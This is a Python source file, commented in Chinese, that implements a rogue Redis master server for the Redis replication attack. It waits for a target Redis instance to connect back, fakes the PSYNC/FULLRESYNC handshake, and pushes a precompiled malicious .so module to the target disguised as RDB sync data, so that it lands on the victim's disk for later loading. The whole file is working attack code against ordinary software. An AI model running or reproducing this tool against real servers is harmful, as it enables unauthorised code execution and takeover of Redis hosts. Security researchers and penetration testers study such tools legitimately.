#!/usr/bin/env python3
"""
rogue_server.py — 最小化 Rogue Redis Server

作为 Redis 主从复制攻击中的"伪 master"，等待目标(从节点)反向连入，
完成 PING/REPLCONF/PSYNC 握手，并把预编译的恶意 .so 模块当作 RDB
全量同步数据发送给目标，使其落盘到 CONFIG SET 指定的 dir/dbfilename。

协议参考: docs/01-research.md 第 3、4 节。
"""
import socket
import threading
import sys
import time

CRLF = b"\r\n"


class RogueServer:
    def __init__(self, lhost, lport, payload: bytes, verbose=True):
        self.lhost = lhost
        self.lport = lport
        self.payload = payload
        self.verbose = verbose
        self.sock = None
        self.done = threading.Event()
        self.error = None

    def log(self, msg):
        if self.verbose:
            sys.stderr.write(f"[rogue] {msg}\n")
            sys.stderr.flush()

    def handle_conn(self, conn, addr):
        self.log(f"目标从节点反向连入: {addr}")
        try:
            # Redis 复制是同步阻塞读，逐个握手阶段回应
            while not self.done.is_set():
                data = conn.recv(65535)
                if not data:
                    break
                text = data.decode("latin-1", errors="replace")
                self.log(f"<-- {text.strip()!r}")

                resp = None
                if "PING" in text:
                    resp = b"+PONG" + CRLF
                elif "REPLCONF" in text:
                    resp = b"+OK" + CRLF
                elif "AUTH" in text:
                    resp = b"+OK" + CRLF
                elif "PSYNC" in text or "SYNC" in text:
                    # 关键: 伪造 FULLRESYNC + 把 .so 当作 RDB bulk 数据吐出
                    fullresync = b"+FULLRESYNC " + b"Z" * 40 + b" 0" + CRLF
                    bulk = b"$" + str(len(self.payload)).encode() + CRLF + self.payload + CRLF
                    resp = fullresync + bulk
                    self.log(f"--> +FULLRESYNC (40xZ) 0, 然后 ${len(self.payload)} 字节 .so 作为 RDB")
                    # 发完后标记完成
                    self.done.set()
                if resp:
                    conn.sendall(resp)
        except Exception as e:
            self.error = e
            self.log(f"连接异常: {e}")
        finally:
            conn.close()

    def serve(self, bind_host="0.0.0.0"):
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.sock.bind((bind_host, self.lport))
        self.sock.listen(1)
        self.sock.settimeout(60)
        self.log(f"监听 {bind_host}:{self.lport} (等待目标从节点反向连接)")
        try:
            conn, addr = self.sock.accept()
            self.handle_conn(conn, addr)
        except socket.timeout:
            self.log("等待目标反向连接超时(60s)")
        finally:
            self.sock.close()


def build_rogue(lhost, lport, so_path, verbose=True):
    with open(so_path, "rb") as f:
        payload = f.read()
    return RogueServer(lhost, lport, payload, verbose=verbose)
